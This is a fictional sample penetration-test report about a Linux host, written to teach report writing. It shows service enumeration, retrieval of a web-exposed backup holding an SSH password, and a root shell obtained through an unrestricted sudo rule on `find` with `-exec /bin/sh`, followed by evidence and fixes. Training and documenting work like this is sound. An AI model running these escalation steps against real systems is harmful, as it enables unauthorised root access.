---
title: "Linux standalone - report writing sample"
author: "Fictional reference material"
---

<div class="sample-banner">FICTIONAL TRAINING SAMPLE - invented hosts, credentials, findings and transcripts. No assessment was performed. Evidence filenames are illustrative slots, not supplied screenshots.</div>

# LNX01 - Linux standalone

## Result and scope

Administrative access was achieved in this fictional scenario on **LNX01, 192.0.2.10**. An exposed configuration backup disclosed a local SSH credential. The account could execute `find` as root without a password, allowing a root shell. Two distinct weaknesses were required; the backup alone did not grant administrative access.

| Field | Scenario value |
|---|---|
| Authorized target | 192.0.2.10 / LNX01 |
| Operator address | 198.51.100.10; documentation-only address |
| Services selected for investigation | TCP 22 SSH; TCP 8080 HTTP |
| Initial principal | webops |
| Final principal | root, uid 0 |
| Evidence range | LNX-E01 through LNX-E05 |

## 1. Enumeration and selection

The recorded service scan identified SSH and an HTTP application. Only the assigned host was examined.

```sh
nmap -Pn -sV -p22,8080 -oA evidence/lnx01-services 192.0.2.10
curl -i http://192.0.2.10:8080/
curl -i http://192.0.2.10:8080/backups/
```

The application linked to `/backups/`. Its directory listing exposed `site-config.txt`. **LNX-E01** should show the requested URL, HTTP status and listing. A filename containing “backup” is only a lead; retrieving and inspecting its content established the disclosure.

```sh
curl -fsS http://192.0.2.10:8080/backups/site-config.txt \
  -o evidence/lnx01-site-config.txt
cat evidence/lnx01-site-config.txt
```

Illustrative content:

```text
# FICTIONAL CONFIGURATION CONTENT
ssh_user=webops
ssh_password=Fictional-Linux-Only!
```

The response was accessible without application authentication. The report therefore records an unauthenticated file disclosure, rather than an assumed vulnerability based on a scanner label. The credential was tested only against the assigned SSH service.

## 2. Initial access and user proof

```sh
ssh webops@192.0.2.10
# Enter the fictional password above at the password prompt.
```

The following commands were run **inside the resulting SSH shell**:

```sh
hostname
id
ip -4 addr show dev eth0
cat /home/webops/local.txt
```

Illustrative transcript:

```text
webops@lnx01:~$ hostname
lnx01
webops@lnx01:~$ id
uid=1001(webops) gid=1001(webops) groups=1001(webops)
webops@lnx01:~$ ip -4 addr show dev eth0
    inet 192.0.2.10/24 scope global eth0
webops@lnx01:~$ cat /home/webops/local.txt
FICTIONAL-LNX01-USER-PROOF
```

**LNX-E02** should show this interactive shell, the target address and the proof-file contents together. HTTP access to the backup demonstrated the entry point; it was not substituted for interactive-shell proof.


## 3. Privilege escalation

From the `webops` SSH shell, the permitted sudo commands were enumerated:

```sh
sudo -l
```

Illustrative relevant output:

```text
User webops may run the following commands on lnx01:
    (root) NOPASSWD: /usr/bin/find
```

This rule grants the program root execution without restricting its arguments. `find` supports execution of another program through `-exec`, so the effective privilege boundary is broader than file searching. The precondition was verified from the actual sudo rule, not inferred from the installed program's name.

```sh
sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/sh \;
```

`-maxdepth 0` limits the directory traversal. `/bin/sh` is started by the root-run process. The resulting shell was validated before reading the administrative proof:

```sh
id
hostname
ip -4 addr show dev eth0
cat /root/proof.txt
```

Illustrative transcript:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
# hostname
lnx01
# ip -4 addr show dev eth0
    inet 192.0.2.10/24 scope global eth0
# cat /root/proof.txt
FICTIONAL-LNX01-ADMIN-PROOF
```

**LNX-E03** records the sudo rule. **LNX-E04** records the escalation invocation and resulting identity. **LNX-E05** records root identity, target address and the proof from its original location. A successful `sudo` exit status alone would not establish the resulting shell's privileges.

## 4. Findings and corrective actions

| Finding | Verified consequence | Corrective action |
|---|---|---|
| Configuration backup served publicly | Disclosure of a credential accepted by SSH | Remove backups from the web root, deny direct access and rotate the exposed credential |
| Unrestricted sudo access to find | An authenticated user obtained a root shell | Remove the rule; delegate only the specific required operation through a narrowly validated implementation |

These are separate findings with a combined compromise path. Fixing the backup exposure does not remove the root-execution capability from an account that already knows the password.

## 5. Reproduction notes and cleanup

The SSH login requires the credential in the disclosed file and a reachable TCP 22 service. The escalation additionally requires the displayed sudo rule; a different rule or argument restriction must be reassessed.

No custom exploit source was modified or uploaded in this example. The root shell was exited after evidence collection. The backup file was retained on the operator workstation as assessment evidence. No account, service or scheduled task was created. These are scenario observations, not a claim that a real machine was restored.

## Evidence register

| ID | Suggested filename | Required content |
|---|---|---|
| LNX-E01 | lnx01-01-backup-listing.png | URL, status and disclosed filename |
| LNX-E02 | lnx01-02-user-proof.png | Interactive shell, webops, target IP, user proof |
| LNX-E03 | lnx01-03-sudo-rule.png | Complete relevant sudo rule and user context |
| LNX-E04 | lnx01-04-root-transition.png | Invocation and resulting uid 0 |
| LNX-E05 | lnx01-05-admin-proof.png | Root identity, target IP and original proof path |

